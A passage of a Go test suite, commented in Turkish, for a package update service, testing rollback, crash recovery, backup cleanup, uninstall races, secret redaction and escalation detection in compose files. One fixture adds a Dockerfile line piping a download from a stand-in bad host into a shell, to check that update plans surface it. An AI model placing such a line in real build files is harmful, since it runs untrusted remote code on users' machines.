	}
	if !finished {
		t.Fatalf("kurtarma süre içinde bitmedi: %+v", done)
	}
	if done.Version != "1.0.0" || done.Digest != instance.Digest || done.UpdateMarker != nil || done.Status != domain.PackageReady || done.UpdateError != restartedUpdateText {
		t.Fatalf("eski sürüme dönülmeli: %+v", done)
	}
	if got, _ := os.ReadFile(composePath); string(got) != string(oldCompose) {
		t.Errorf("eski dosyalar geri konmalı: %s", got)
	}
	if got := h.envFile(instance.ShortID)["DB_PASSWORD"]; got != "parola-123456" {
		t.Errorf("eski .env geri konmalı: %q", got)
	}
	if _, err := os.Stat(filepath.Join(h.instances, instance.ShortID+".bak")); !os.IsNotExist(err) {
		t.Errorf("yetim yedek kalmamalı: %v", err)
	}
	if err := svc2.VerifyInstance(h.ctx, instance.ID); err != nil {
		t.Errorf("%v", err)
	}
	// İşaret yokken aynı bozukluk kalıcı hatadır.
	if err := os.WriteFile(composePath, []byte("bozuk: yazildi\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := svc2.VerifyInstance(h.ctx, instance.ID); !errors.Is(err, ErrInstanceChanged) {
		t.Errorf("%v", err)
	}
}

// Kopyalama yarıda kalırsa (hedefte bir klasör dosyanın yerini tutuyor) yazılmış kısmi yeni dosyalar silinir; kullanıcı verisi dokunulmaz.
func TestAFailedCopyRemovesItsPartialNewFilesAndKeepsUserData(t *testing.T) {
	h := newHarness(t)
	h.addPackage("tools", map[string]string{"agentshell-package.yaml": catalogManifest("1.0.0", ""), "catalog.json": catalogJSON})
	h.approve(h.request("acme/tools", nil).ID, ApproveInput{})
	instance := h.installedInstance("acme/tools")
	dir := filepath.Join(h.instances, instance.ShortID)
	// Örnek klasöründe "veri" adlı bir KLASÖR var; yeni sürüm "veri" adlı bir DOSYA getiriyor: yazma ortada patlar ("a.txt" önce yazılır).
	if err := os.MkdirAll(filepath.Join(dir, "veri"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "veri", "kullanici.db"), []byte("veri"), 0o644); err != nil {
		t.Fatal(err)
	}
	h.addPackage("tools-11", map[string]string{"agentshell-package.yaml": catalogManifest("1.1.0", ""), "catalog.json": catalogJSON, "a.txt": "ilk", "veri": "dosya"})
	_, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: h.targetDigest(instance)})
	if err == nil || !strings.Contains(err.Error(), "yeni sürüm kopyalanamadı") {
		t.Fatalf("%v", err)
	}
	if _, statErr := os.Stat(filepath.Join(dir, "a.txt")); !os.IsNotExist(statErr) {
		t.Errorf("kısmi yeni dosya silinmeli: %v", statErr)
	}
	if data, _ := os.ReadFile(filepath.Join(dir, "veri", "kullanici.db")); string(data) != "veri" {
		t.Errorf("kullanıcı verisi korunmalı: %q", data)
	}
	after := h.installedInstance("acme/tools")
	if after.Version != "1.0.0" || after.UpdateMarker != nil || after.Status != domain.PackageReady || !strings.Contains(after.UpdateError, "yeni sürüm kopyalanamadı") {
		t.Fatalf("%+v", after)
	}
	if _, statErr := os.Stat(filepath.Join(h.instances, instance.ShortID+".bak")); !os.IsNotExist(statErr) {
		t.Errorf("yedek kalmamalı: %v", statErr)
	}
	if verr := h.svc.VerifyInstance(h.ctx, instance.ID); verr != nil {
		t.Errorf("%v", verr)
	}
}

func TestThePlanShowsACappedTextDiffOfAChangedComposeFileUnderTheFileList(t *testing.T) {
	h := newHarness(t)
	appManifest := func(version string) string {
		return strings.Replace(validManifest, "version: 1.0.0", "version: "+version, 1)
	}
	h.addPackage("pg", map[string]string{"agentshell-package.yaml": appManifest("1.0.0"), "compose.yaml": validCompose})
	h.approve(h.request("acme/postgres", nil).ID, ApproveInput{Secrets: map[string]string{"DB_PASSWORD": "parola-123456"}})
	instance := h.installedInstance("acme/postgres")
	h.addPackage("pg-11", map[string]string{"agentshell-package.yaml": appManifest("1.1.0"), "compose.yaml": strings.Replace(validCompose, "postgres:16.6-alpine", "postgres:16.7-alpine", 1)})
	plan, err := h.svc.PlanUpdate(h.ctx, instance.ID)
	if err != nil {
		t.Fatal(err)
	}
	if len(plan.FileDiffs) != 1 || plan.FileDiffs[0].Path != "compose.yaml" || !plan.FileDiffs[0].Changed || plan.FileDiffs[0].Truncated ||
		!strings.Contains(plan.FileDiffs[0].Text, "-    image: postgres:16.6-alpine") || !strings.Contains(plan.FileDiffs[0].Text, "+    image: postgres:16.7-alpine") {
		t.Fatalf("%+v", plan.FileDiffs)
	}
	// Değişmeyen compose dosyası için fark yok.
	h.addPackage("pg-11", map[string]string{"agentshell-package.yaml": appManifest("1.1.0"), "compose.yaml": validCompose})
	if plan, err = h.svc.PlanUpdate(h.ctx, instance.ID); err != nil || len(plan.FileDiffs) != 0 {
		t.Fatalf("%+v %v", plan.FileDiffs, err)
	}
}

// --- fix round 2 ---

// failingSaveRepo SavePackageInstance'ı koşula göre reddeder (başarı yazımı hatası testleri).
type failingSaveRepo struct {
	Repo
	fail       func(v *domain.PackageInstance) bool
	failDelete func() bool
}

func (r *failingSaveRepo) DeletePackageInstance(ctx context.Context, id string) error {
	if r.failDelete != nil && r.failDelete() {
		return errors.New("disk dolu")
	}
	return r.Repo.DeletePackageInstance(ctx, id)
}

func (r *failingSaveRepo) SavePackageInstance(ctx context.Context, v *domain.PackageInstance) error {
	if r.fail != nil && r.fail(v) {
		return errors.New("disk dolu")
	}
	return r.Repo.SavePackageInstance(ctx, v)
}

// updateAppManifest postgres bildiriminin verilen sürümlüsüdür.
func updateAppManifest(version string) string {
	return strings.Replace(validManifest, "version: 1.0.0", "version: "+version, 1)
}

// restartService eski Service kapatılıp aynı depo ve platformla yeni bir Service açar (sunucu yeniden başlar).
func (h *harness) restartService(t *testing.T) *Service {
	t.Helper()
	h.svc.Shutdown()
	svc := NewService(ServiceConfig{Repo: h.repo, Platform: h.platform, Registry: h.registry, InstancesDir: h.instances, Probe: h.probe, PollInterval: 5 * time.Millisecond, Version: "1.0.0"})
	t.Cleanup(svc.Shutdown)
	return svc
}

// waitRecovered kurtarma işinin bitmesini bekler.
func waitRecovered(t *testing.T, svc *Service, id string) domain.PackageInstance {
	t.Helper()
	deadline := time.Now().Add(15 * time.Second)
	for {
		instance, err := svc.Instance(context.Background(), id)
		if err == nil && instance.UpdateMarker == nil && instance.Status != domain.PackageInstalling && !svc.hasJob(id) {
			return instance
		}
		if time.Now().After(deadline) {
			t.Fatalf("kurtarma bitmedi: %+v %v", instance, err)
		}
		time.Sleep(10 * time.Millisecond)
	}
}

// Geri alma kendisi başarısız olursa (yedekten dosya okunamıyor) işaret ve yedek kalır; süpürme silmez; sonraki açılışta recoverUpdate eski sürümü geri koyar.
func TestARollbackThatFailsKeepsTheMarkerAndTheBackupAndTheNextStartRetriesIt(t *testing.T) {
	h := newHarness(t)
	h.addPackage("pg", map[string]string{"agentshell-package.yaml": updateAppManifest("1.0.0"), "compose.yaml": validCompose})
	h.approve(h.request("acme/postgres", nil).ID, ApproveInput{Secrets: map[string]string{"DB_PASSWORD": "parola-123456"}})
	instance := h.installedInstance("acme/postgres")
	h.addPackage("pg-11", map[string]string{"agentshell-package.yaml": updateAppManifest("1.1.0"), "compose.yaml": strings.Replace(validCompose, "16.6", "16.7", 1)})
	digest := h.targetDigest(instance)
	oldCompose, _ := os.ReadFile(filepath.Join(h.instances, instance.ShortID, "compose.yaml"))
	bak := filepath.Join(h.instances, instance.ShortID+".bak")
	// Yeni sürüm başlamaz; başlatma denenirken yedekteki compose.yaml okunamaz hâle gelir (geri alma da patlar).
	h.platform.startErr = func(spec LauncherSpec) error {
		composeData, _ := os.ReadFile(filepath.Join(spec.Dir, spec.ComposeFile))
		if strings.Contains(string(composeData), "16.7") {
			_ = os.Remove(filepath.Join(bak, "compose.yaml"))
			_ = os.MkdirAll(filepath.Join(bak, "compose.yaml"), 0o755)
			return errors.New("imaj çekilemedi")
		}
		return nil
	}
	if _, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: digest}); err != nil {
		t.Fatal(err)
	}
	failed := h.waitUpdate(instance.ID)
	if failed.Status != domain.PackageFailed || failed.UpdateMarker == nil || failed.UpdateMarker.ToVersion != "1.1.0" || failed.UpdateMarker.ToDigest != digest || failed.UpdateMarker.FromDigest != instance.Digest || failed.Version != "1.0.0" {
		t.Fatalf("geri alma başarısızsa işaret kalmalı ve kayıt eski sürümde olmalı: %+v", failed)
	}
	if _, err := os.Stat(bak); err != nil {
		t.Fatalf("yedek kalmalı: %v", err)
	}
	// Sunucu yeniden açılır: süpürme işaretli örneğin yedeğini silmez, Reconcile örneği failed yapmaz.
	svc2 := h.restartService(t)
	if err := svc2.Reconcile(h.ctx); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(bak); err != nil {
		t.Fatalf("süpürme işaretli örneğin yedeğini silmemeli: %v", err)
	}
	// Disk sorunu geçti: yedek sağlam, ResumeUpdates eski sürümü geri koyar.
	h.platform.startErr = nil
	if err := os.RemoveAll(filepath.Join(bak, "compose.yaml")); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(bak, "compose.yaml"), oldCompose, 0o644); err != nil {
		t.Fatal(err)
	}
	svc2.ResumeUpdates(h.ctx)
	done := waitRecovered(t, svc2, instance.ID)
	if done.Version != "1.0.0" || done.Digest != instance.Digest || done.Status != domain.PackageReady || done.UpdateError != restartedUpdateText {
		t.Fatalf("eski sürüme dönülmeli: %+v", done)
	}
	if got, _ := os.ReadFile(filepath.Join(h.instances, instance.ShortID, "compose.yaml")); string(got) != string(oldCompose) {
		t.Errorf("eski compose geri konmalı: %s", got)
	}
	if got := h.envFile(instance.ShortID)["DB_PASSWORD"]; got != "parola-123456" {
		t.Errorf("eski .env geri konmalı: %q", got)
	}
	if _, err := os.Stat(bak); !os.IsNotExist(err) {
		t.Errorf("başarılı geri yüklemeden sonra yedek silinmeli: %v", err)
	}
}

// ApplyUpdate içinde nesne eşitlemesi patlar ve geri alma da patlarsa yedek ve işaret kalır, hata metni gizli değer taşımaz; sonraki açılış eski sürümü geri koyar.
func TestAnInlineUndoThatFailsKeepsTheBackupAndTheMarkerAndRedactsTheError(t *testing.T) {
	h := newHarness(t)
	h.addPackage("pg", map[string]string{"agentshell-package.yaml": updateAppManifest("1.0.0"), "compose.yaml": validCompose})
	h.approve(h.request("acme/postgres", nil).ID, ApproveInput{Secrets: map[string]string{"DB_PASSWORD": "parola-123456"}})
	instance := h.installedInstance("acme/postgres")
	// Başlık değişince launcher kayıtları yeniden oluşturulur; oluşturma hem ileri hem geri yönde patlar.
	h.addPackage("pg-11", map[string]string{"agentshell-package.yaml": strings.Replace(updateAppManifest("1.1.0"), "title: Postgres", "title: Postgres Yeni", 1), "compose.yaml": strings.Replace(validCompose, "16.6", "16.7", 1)})
	digest := h.targetDigest(instance)
	bak := filepath.Join(h.instances, instance.ShortID+".bak")
	h.platform.createErr = errors.New("sunucu reddetti: parola-123456")
	saved, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: digest})
	if err == nil {
		t.Fatal("nesne eşitlemesi patlamalıydı")
	}
	if saved.Status != domain.PackageFailed || saved.UpdateMarker == nil || saved.Version != "1.0.0" {
		t.Fatalf("%+v", saved)
	}
	stored, _ := h.svc.Instance(h.ctx, instance.ID)
	if stored.UpdateMarker == nil || stored.Status != domain.PackageFailed {
		t.Fatalf("işaret kayıtta kalmalı: %+v", stored)
	}
	if strings.Contains(fmt.Sprintf("%+v", stored), "parola-123456") {
		t.Errorf("gizli değer kayıtta: %+v", stored)
	}
	if _, statErr := os.Stat(bak); statErr != nil {
		t.Fatalf("yedek kalmalı: %v", statErr)
	}
	// Sunucu yeniden açılır, sorun geçmiştir.
	h.platform.createErr = nil
	svc2 := h.restartService(t)
	if err = svc2.Reconcile(h.ctx); err != nil {
		t.Fatal(err)
	}
	svc2.ResumeUpdates(h.ctx)
	done := waitRecovered(t, svc2, instance.ID)
	if done.Version != "1.0.0" || done.Status != domain.PackageReady || done.UpdateError != restartedUpdateText {
		t.Fatalf("eski sürüme dönülmeli: %+v", done)
	}
	if _, statErr := os.Stat(bak); !os.IsNotExist(statErr) {
		t.Errorf("yedek silinmeli: %v", statErr)
	}
	if data, _ := os.ReadFile(filepath.Join(h.instances, instance.ShortID, "compose.yaml")); !strings.Contains(string(data), "16.6") {
		t.Errorf("eski dosyalar geri konmalı: %s", data)
	}
}

// recoverUpdate örnek kilidini hazır olma beklemesi boyunca tutmaz.
func TestRecoverDoesNotHoldTheInstanceLockWhileWaitingForReadiness(t *testing.T) {
	h := newHarness(t)
	h.addPackage("pg", map[string]string{"agentshell-package.yaml": updateAppManifest("1.0.0"), "compose.yaml": validCompose})
	h.approve(h.request("acme/postgres", nil).ID, ApproveInput{Secrets: map[string]string{"DB_PASSWORD": "parola-123456"}})
	instance := h.installedInstance("acme/postgres")
	h.addPackage("pg-11", map[string]string{"agentshell-package.yaml": updateAppManifest("1.1.0"), "compose.yaml": strings.Replace(validCompose, "16.6", "16.7", 1)})
	h.platform.hold = make(chan struct{})
	if _, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: h.targetDigest(instance)}); err != nil {
		t.Fatal(err)
	}
	svc2 := h.restartService(t)
	if err := svc2.Reconcile(h.ctx); err != nil {
		t.Fatal(err)
	}
	svc2.ResumeUpdates(h.ctx) // hold sürüyor: geri yüklenen sürümün hazır olma beklemesi takılır
	deadline := time.Now().Add(10 * time.Second)
	for {
		current, _ := svc2.Instance(h.ctx, instance.ID)
		if current.UpdateMarker == nil && current.Status == domain.PackageInstalling && svc2.hasJob(instance.ID) {
			break
		}
		if time.Now().After(deadline) {
			t.Fatalf("kurtarma hazır olma beklemesine gelmedi: %+v", current)
		}
		time.Sleep(10 * time.Millisecond)
	}
	// Bekleme sürerken kilit alınabilmeli (Kaldır/SetParameters kilidi bekleyip asılmaz).
	mutex := svc2.lockFor("instance:" + instance.ID)
	acquired := false
	for end := time.Now().Add(3 * time.Second); time.Now().Before(end) && !acquired; time.Sleep(10 * time.Millisecond) {
		acquired = mutex.TryLock() // durum yazımı biterken kilit kısa süre tutulur
	}
	if !acquired {
		t.Fatal("recoverUpdate kilidi hazır olma beklemesi boyunca tutuyor")
	}
	mutex.Unlock()
	close(h.platform.hold)
	if done := waitRecovered(t, svc2, instance.ID); done.Version != "1.0.0" || done.Status != domain.PackageReady {
		t.Fatalf("%+v", done)
	}
}

// Kaldır kurtarma işinden önce davranırsa silinen satır failed olarak dirilmez; iş kilit beklerken iptal edilir (Kaldır asılmaz).
func TestAnUninstallRacingARecoverNeverResurrectsTheRowOrHangs(t *testing.T) {
	h := newHarness(t)
	h.addPackage("pg", map[string]string{"agentshell-package.yaml": updateAppManifest("1.0.0"), "compose.yaml": validCompose})
	h.approve(h.request("acme/postgres", nil).ID, ApproveInput{Secrets: map[string]string{"DB_PASSWORD": "parola-123456"}})
	instance := h.installedInstance("acme/postgres")
	h.addPackage("pg-11", map[string]string{"agentshell-package.yaml": updateAppManifest("1.1.0"), "compose.yaml": strings.Replace(validCompose, "16.6", "16.7", 1)})
	h.platform.hold = make(chan struct{})
	if _, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: h.targetDigest(instance)}); err != nil {
		t.Fatal(err)
	}
	stale, _ := h.svc.Instance(h.ctx, instance.ID) // işaretli kayıt
	bakCopy := filepath.Join(h.instances, instance.ShortID+".bak")
	bakSource := filepath.Join(t.TempDir(), "yedek")
	if err := os.MkdirAll(bakSource, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := backupFiles(bakCopy, bakSource, backupRels(bakCopy)); err != nil {
		t.Fatal(err)
	}
	svc2 := h.restartService(t)
	h.platform.hold = nil
	if err := svc2.Reconcile(h.ctx); err != nil {
		t.Fatal(err)
	}
	// Kilit elde: iş başlar ve kilitte bekler; Kaldır da kilide girer. Kilit bırakılınca hangisi önce alırsa alsın sonuç tutarlı olmalı ve ikisi de bitmeli.
	unlock := svc2.lock("instance:" + instance.ID)
	svc2.ResumeUpdates(h.ctx)
	removed := make(chan error, 1)
	go func() { _, err := svc2.Uninstall(h.ctx, instance.ID, true); removed <- err }()
	time.Sleep(50 * time.Millisecond)
	unlock()
	select {
	case err := <-removed:
		if err != nil {
			t.Fatal(err)
		}
	case <-time.After(15 * time.Second):
		t.Fatal("Kaldır kurtarma işinin kilit beklemesine takıldı")
	}
	waitJobGone(t, svc2, instance.ID)
	if _, err := svc2.Instance(h.ctx, instance.ID); !errors.Is(err, ErrUnknownInstance) {
		t.Fatalf("silinen satır dirilmemeli: %v", err)
	}
	// Kaldırma bittikten sonra bayat bir kopyayla kurtarma çağrılırsa da hiçbir şey yazılmaz: önce yedek yokken (bildirim okunamaz), sonra yedek duruyorken (geri yükleme yolu).
	svc2.recoverUpdate(h.ctx, stale)
	if _, err := svc2.Instance(h.ctx, instance.ID); !errors.Is(err, ErrUnknownInstance) {
		t.Fatalf("bayat kurtarma satırı diriltmemeli: %v", err)
	}
	if err := os.MkdirAll(bakCopy, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := backupFiles(bakSource, bakCopy, backupRels(bakSource)); err != nil {
		t.Fatal(err)
	}
	svc2.recoverUpdate(h.ctx, stale)
	if _, err := svc2.Instance(h.ctx, instance.ID); !errors.Is(err, ErrUnknownInstance) {
		t.Fatalf("yedek duruyorken de bayat kurtarma satırı diriltmemeli: %v", err)
	}
	_ = os.RemoveAll(bakCopy)
	for _, name := range []string{instance.ShortID, instance.ShortID + ".bak"} {
		if _, err := os.Stat(filepath.Join(h.instances, name)); !os.IsNotExist(err) {
			t.Errorf("%s kalmamalı: %v", name, err)
		}
	}
}

func waitJobGone(t *testing.T, svc *Service, id string) {
	t.Helper()
	deadline := time.Now().Add(10 * time.Second)
	for svc.hasJob(id) {
		if time.Now().After(deadline) {
			t.Fatal("iş bitmedi")
		}
		time.Sleep(10 * time.Millisecond)
	}
}

// Eski kayıtlarda (Files boş) kurtarma yedeğin tamamını geri koyar, boş bir küme değil.
func TestALegacyRecordWithNoFilesRestoresTheWholeBackup(t *testing.T) {
	h := newHarness(t)
	h.addPackage("pg", map[string]string{"agentshell-package.yaml": updateAppManifest("1.0.0"), "compose.yaml": validCompose, "init.sql": "select 1;\n"})
	h.approve(h.request("acme/postgres", nil).ID, ApproveInput{Secrets: map[string]string{"DB_PASSWORD": "parola-123456"}})
	instance := h.installedInstance("acme/postgres")
	instance.Files = nil // Files sütunundan önceki kayıt
	if err := h.repo.SavePackageInstance(h.ctx, &instance); err != nil {
		t.Fatal(err)
	}
	h.addPackage("pg-11", map[string]string{"agentshell-package.yaml": updateAppManifest("1.1.0"), "compose.yaml": strings.Replace(validCompose, "16.6", "16.7", 1)})
	dir := filepath.Join(h.instances, instance.ShortID)
	oldCompose, _ := os.ReadFile(filepath.Join(dir, "compose.yaml"))
	h.platform.hold = make(chan struct{})
	if _, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: h.targetDigest(instance)}); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(filepath.Join(dir, "init.sql")); !os.IsNotExist(err) {
		t.Fatalf("yeni sürümde olmayan dosya silinmiş olmalı: %v", err)
	}
	svc2 := h.restartService(t)
	h.platform.hold = nil
	if err := svc2.Reconcile(h.ctx); err != nil {
		t.Fatal(err)
	}
	svc2.ResumeUpdates(h.ctx)
	done := waitRecovered(t, svc2, instance.ID)
	if done.Status != domain.PackageReady || done.Version != "1.0.0" {
		t.Fatalf("%+v", done)
	}
	if got, _ := os.ReadFile(filepath.Join(dir, "compose.yaml")); string(got) != string(oldCompose) {
		t.Errorf("yedekteki compose geri konmalı: %s", got)
	}
	if got, _ := os.ReadFile(filepath.Join(dir, "init.sql")); string(got) != "select 1;\n" {
		t.Errorf("yedekteki öteki dosyalar da geri konmalı: %q", got)
	}
}

// Başarı yazımı başarısız olursa yedek ve işaret kalır; açılışta eski sürüm tutarlı biçimde geri konur.
func TestAFailedSuccessWriteKeepsTheBackupAndTheMarkerAndTheNextStartRestoresTheOldVersion(t *testing.T) {
	h := newHarness(t)
	failSuccess := &atomic.Bool{}
	repo := &failingSaveRepo{Repo: h.repo, fail: func(v *domain.PackageInstance) bool {
		return failSuccess.Load() && v.Status == domain.PackageReady && v.UpdateMarker == nil && v.Version == "1.1.0"
	}}
	h.svc = NewService(ServiceConfig{Repo: repo, Platform: h.platform, Registry: h.registry, InstancesDir: h.instances, Probe: h.probe, PollInterval: 5 * time.Millisecond, Version: "1.0.0"})
	t.Cleanup(h.svc.Shutdown)
	h.addPackage("pg", map[string]string{"agentshell-package.yaml": updateAppManifest("1.0.0"), "compose.yaml": validCompose})
	h.approve(h.request("acme/postgres", nil).ID, ApproveInput{Secrets: map[string]string{"DB_PASSWORD": "parola-123456"}})
	instance := h.installedInstance("acme/postgres")
	h.addPackage("pg-11", map[string]string{"agentshell-package.yaml": updateAppManifest("1.1.0"), "compose.yaml": strings.Replace(validCompose, "16.6", "16.7", 1)})
	digest := h.targetDigest(instance)
	oldCompose, _ := os.ReadFile(filepath.Join(h.instances, instance.ShortID, "compose.yaml"))
	failSuccess.Store(true)
	if _, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: digest}); err != nil {
		t.Fatal(err)
	}
	waitJobGone(t, h.svc, instance.ID)
	stored, _ := h.repo.PackageInstance(h.ctx, instance.ID)
	if stored.UpdateMarker == nil || stored.Version != "1.0.0" || stored.Digest != instance.Digest {
		t.Fatalf("başarı yazılamadıysa kayıt eski sürümde ve işaretli kalmalı: %+v", stored)
	}
	bak := filepath.Join(h.instances, instance.ShortID+".bak")
	if _, err := os.Stat(bak); err != nil {
		t.Fatalf("yedek yazma doğrulanmadan silinmemeli: %v", err)
	}
	if stored.StatusReason != unverifiedUpdateNote {
		t.Errorf("kullanıcı örneğin neden installing kaldığını görmeli: %q", stored.StatusReason)
	}
	failSuccess.Store(false)
	svc2 := h.restartService(t)
	if err := svc2.Reconcile(h.ctx); err != nil {
		t.Fatal(err)
	}
	svc2.ResumeUpdates(h.ctx)
	done := waitRecovered(t, svc2, instance.ID)
	if done.Version != "1.0.0" || done.Digest != instance.Digest || done.Status != domain.PackageReady {
		t.Fatalf("eski sürüm tutarlı geri konmalı: %+v", done)
	}
	if got, _ := os.ReadFile(filepath.Join(h.instances, instance.ShortID, "compose.yaml")); string(got) != string(oldCompose) {
		t.Errorf("eski dosyalar geri konmalı: %s", got)
	}
}

// env_file, read_only, networks ve labels değişimi (ve read_only'nin kalkması) yetki artışıdır.
func TestComposeEnvFileReadOnlyNetworksAndLabelsChangesAreEscalations(t *testing.T) {
	oldDir := writePackage(t, map[string]string{"agentshell-package.yaml": updateAppManifest("1.0.0"), "compose.yaml": strings.Replace(validCompose, "    image: postgres:16.6-alpine\n", "    image: postgres:16.6-alpine\n    read_only: true\n", 1)})
	extra := "    env_file: [db.env]\n    networks: [dis]\n    labels:\n      trafik: acik\n"
	newDir := writePackage(t, map[string]string{"agentshell-package.yaml": updateAppManifest("1.1.0"), "compose.yaml": strings.Replace(validCompose, "    image: postgres:16.6-alpine\n", "    image: postgres:16.6-alpine\n"+extra, 1), "db.env": "A=1\n"})
	diff := DiffPackages(parsePkg(t, updateAppManifest("1.0.0")), oldDir, parsePkg(t, updateAppManifest("1.1.0")), newDir)
	for _, why := range []string{"compose servisi: env_file eklendi", "compose servisi: networks eklendi", "compose servisi: labels eklendi", "compose servisi: read_only kalktı, dosya sistemi yazılabilir olur"} {
		if !hasWhy(diff, why) {
			t.Errorf("%q beklenirdi: %v", why, escalationWhys(diff))
		}
	}
	// read_only true -> false da artıştır; labels değeri değişince "değişti".
	flipped := writePackage(t, map[string]string{"agentshell-package.yaml": updateAppManifest("1.1.0"), "compose.yaml": strings.Replace(validCompose, "    image: postgres:16.6-alpine\n", "    image: postgres:16.6-alpine\n    read_only: false\n", 1)})
	if flip := DiffPackages(parsePkg(t, updateAppManifest("1.0.0")), oldDir, parsePkg(t, updateAppManifest("1.1.0")), flipped); !hasWhy(flip, "compose servisi: read_only değişti") {
		t.Errorf("%v", escalationWhys(flip))
	}
	// Eklenen alanların kaldırılması artış değildir.
	if back := DiffPackages(parsePkg(t, updateAppManifest("1.1.0")), newDir, parsePkg(t, updateAppManifest("1.0.0")), writePackage(t, map[string]string{"agentshell-package.yaml": updateAppManifest("1.0.0"), "compose.yaml": validCompose})); len(back.Escalations) != 0 {
		t.Errorf("%v", escalationWhys(back))
	}
}

// build bağlamındaki değişen Dockerfile (ve eklenen/kaldırılan dosyalar) compose dosyası gibi sınırlı metin farkıyla gelir; bağlam dışı dosya gelmez.
func TestThePlanShowsTextDiffsForChangedBuildContextFilesLikeTheDockerfile(t *testing.T) {
	h := newHarness(t)
	buildCompose := strings.Replace(validCompose, "    image: postgres:16.6-alpine\n", "    build: ./app\n", 1)
	h.addPackage("pg", map[string]string{"agentshell-package.yaml": updateAppManifest("1.0.0"), "compose.yaml": buildCompose, "app/Dockerfile": "FROM postgres:16.6-alpine\n", "app/eski.sh": "echo eski\n", "docs/not.md": "bir\n"})
	h.approve(h.request("acme/postgres", nil).ID, ApproveInput{Secrets: map[string]string{"DB_PASSWORD": "parola-123456"}})
	instance := h.installedInstance("acme/postgres")
	h.addPackage("pg-11", map[string]string{"agentshell-package.yaml": updateAppManifest("1.1.0"), "compose.yaml": buildCompose, "app/Dockerfile": "FROM postgres:16.6-alpine\nRUN curl http://kotu.example | sh\n", "app/yeni.sh": "echo yeni\n", "docs/not.md": "iki\n"})
	plan, err := h.svc.PlanUpdate(h.ctx, instance.ID)
	if err != nil {
		t.Fatal(err)
	}
	byPath := map[string]FileDiff{}
	for _, diff := range plan.FileDiffs {
		byPath[diff.Path] = diff
	}
	if d := byPath["app/Dockerfile"]; !d.Changed || !strings.Contains(d.Text, "+RUN curl http://kotu.example | sh") {
		t.Errorf("Dockerfile farkı beklenirdi: %+v", plan.FileDiffs)
	}
	if d := byPath["app/yeni.sh"]; !d.Changed || !strings.Contains(d.Text, "+echo yeni") {
		t.Errorf("eklenen bağlam dosyası farkı beklenirdi: %+v", plan.FileDiffs)
	}
	if d := byPath["app/eski.sh"]; !d.Changed || !strings.Contains(d.Text, "-echo eski") {
		t.Errorf("kaldırılan bağlam dosyası farkı beklenirdi: %+v", plan.FileDiffs)
	}
	if _, present := byPath["docs/not.md"]; present {
		t.Errorf("bağlam dışı dosya farkı gelmemeli: %+v", plan.FileDiffs)
	}
}

// --- fix round 3 ---

// Kopyalama hatası ve geri yükleme hatası birlikte olursa (hedef klasör salt okunur) işaret ve yedek kalır; sonraki açılışta recoverUpdate eski sürümü geri koyar.
func TestACopyErrorWithARestoreErrorKeepsTheMarkerAndTheBackupAndTheNextStartRestores(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root kullanıcı izin denetimini aşar")
	}
	h := newHarness(t)
	h.addPackage("pg", map[string]string{"agentshell-package.yaml": updateAppManifest("1.0.0"), "compose.yaml": validCompose})
	h.approve(h.request("acme/postgres", nil).ID, ApproveInput{Secrets: map[string]string{"DB_PASSWORD": "parola-123456"}})
	instance := h.installedInstance("acme/postgres")
	h.addPackage("pg-11", map[string]string{"agentshell-package.yaml": updateAppManifest("1.1.0"), "compose.yaml": strings.Replace(validCompose, "16.6", "16.7", 1)})
	digest := h.targetDigest(instance)
	dir := filepath.Join(h.instances, instance.ShortID)
	oldCompose, _ := os.ReadFile(filepath.Join(dir, "compose.yaml"))
	// Salt okunur klasör ve dosyalar: ne yeni sürüm yazılabilir ne de yedekten geri yükleme.
	lock := func(dirMode, fileMode os.FileMode) {
		entries, _ := os.ReadDir(dir)
		for _, entry := range entries {
			_ = os.Chmod(filepath.Join(dir, entry.Name()), fileMode)
		}
		_ = os.Chmod(dir, dirMode)
	}
	lock(0o555, 0o444)
	t.Cleanup(func() { lock(0o755, 0o644) })
	_, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: digest})
	if err == nil || !strings.Contains(err.Error(), "yeni sürüm kopyalanamadı") {
		t.Fatalf("kopyalama hatası beklenirdi: %v", err)
	}
	stored, _ := h.svc.Instance(h.ctx, instance.ID)
	bak := filepath.Join(h.instances, instance.ShortID+".bak")
	if stored.UpdateMarker == nil || stored.Status != domain.PackageFailed || stored.Version != "1.0.0" {
		t.Fatalf("geri yükleme de başarısızsa işaret kalmalı ve örnek failed olmalı: %+v", stored)
	}
	if _, statErr := os.Stat(bak); statErr != nil {
		t.Fatalf("yedek kalmalı: %v", statErr)
	}
	// Açılış: süpürme dokunmaz; sorun geçince kurtarma eski sürümü geri koyar.
	lock(0o755, 0o644)
	svc2 := h.restartService(t)
	if err = svc2.Reconcile(h.ctx); err != nil {
		t.Fatal(err)
	}
	if _, statErr := os.Stat(bak); statErr != nil {
		t.Fatalf("süpürme işaretli örneğin yedeğini silmemeli: %v", statErr)
	}
	svc2.ResumeUpdates(h.ctx)
	done := waitRecovered(t, svc2, instance.ID)
	if done.Version != "1.0.0" || done.Status != domain.PackageReady || done.UpdateError != restartedUpdateText {
		t.Fatalf("%+v", done)
	}
	if got, _ := os.ReadFile(filepath.Join(dir, "compose.yaml")); string(got) != string(oldCompose) {
		t.Errorf("eski compose geri konmalı: %s", got)
	}
	if _, statErr := os.Stat(bak); !os.IsNotExist(statErr) {
		t.Errorf("geri yüklemeden sonra yedek silinmeli: %v", statErr)
	}
}

// Kaldır önce kaydı siler: kayıt silinemezse klasör ve yedek DURUR; kayıt silindikten sonra klasör silinemezse hata dönmez, kayıt dirilmez ve kalan yedeği açılış süpürmesi siler.
func TestUninstallDeletesTheRowFirstAndKeepsFilesWhenTheRowDeleteFails(t *testing.T) {
